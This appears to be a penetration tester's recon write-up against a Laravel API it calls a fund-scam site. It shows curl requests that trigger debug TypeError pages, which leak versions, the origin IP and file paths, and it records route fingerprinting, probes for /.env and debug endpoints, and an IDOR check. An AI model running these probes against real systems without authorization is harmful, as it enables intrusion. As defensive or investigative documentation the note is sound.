# Laravel APP_DEBUG type-error oracle — 某 CN 会员盘案例 (2026-11)

Target: CN fund-scam member API on nginx :7071 (Laravel 12.57.0, PHP 8.3.36).
Direct-IP origin is whitelist-gated; only the CDN/front port is reachable.

## Trigger

```bash
curl -s -X POST http://<front>:7071/api/auth/check/phone \
  -H 'Content-Type: application/json' -d '{"phone":["13700000000"]}'
# 500, HTML page with: const markdown = '...'

curl -s -X POST ... -H 'Accept: application/json' -d '{"phone":["13700000000"]}'
# 500, structured JSON:
# {"message":"substr(): Argument #1 ($string) must be of type string, array given",
#  "exception":"TypeError",
#  "file":"/www/wwwroot/<origin-ip>_9987/app/helpers.php","line":945,"trace":[...]}
```

## What leaked

- framework/PHP versions from the markdown card: `Laravel 12.57.0`, `PHP 8.3.36`;
- app domain in the card header: `<sibling-domain>` (sibling of the known front domain);
- origin: `/www/wwwroot/<origin-ip>_9987/` → real server `<origin-ip>`, BT panel,
  site dir port `9987` (BT convention `<ip>_<port>`);
- app code layout: `app/helpers.php` (checkPhoneNumber → substr),
  `app/Http/Controllers/Api/Auth/LoginController.php` (checkPhone:39),
  `app/Http/Middleware/JsonResponseModifier.php`.

## Route discrimination observed

- `/api/user/info` GET (known route, wrong verb) → styled Symfony/Laravel page
  "An Error Occurred: Method Not Allowed";
- `/api/user/list`, `/api/admin/login` (unknown) → plain nginx 404 body
  (`<center><h1>404 Not Found</h1></center><hr><center>nginx</center>`);
- `/_ignition/health-check`, `/_debugbar/*`, `/telescope/*`, `/.env` → 404/502 at nginx,
  i.e. debug UI not proxied despite APP_DEBUG.

Wordlist GET-fuzz (26 prefixes × ~80 words) found only already-known routes
(`/api/common/banner`, `/api/services/config` → 405) — cheap way to confirm "no hidden
admin module under /api/*" before spending brute budget elsewhere.

## Endpoint-level caveat

`POST /api/user/withdrawal/record` with `{"page":"x"}` returned 500 with a **bare**
"Server Error" page (no stack, no JSON trace even with Accept: application/json) —
unlike the auth endpoints. Exceptions raised in that path don't render the debug page.
Do not use a single endpoint's bare 500 to conclude APP_DEBUG is off.

## Self-scoped check

`POST /api/user/info` with `{"id":1}`, `{"uid":1}`, `{"user_id":1}` all returned the
logged-in user's own record (same uid/phone/name) → no IDOR, id param ignored.
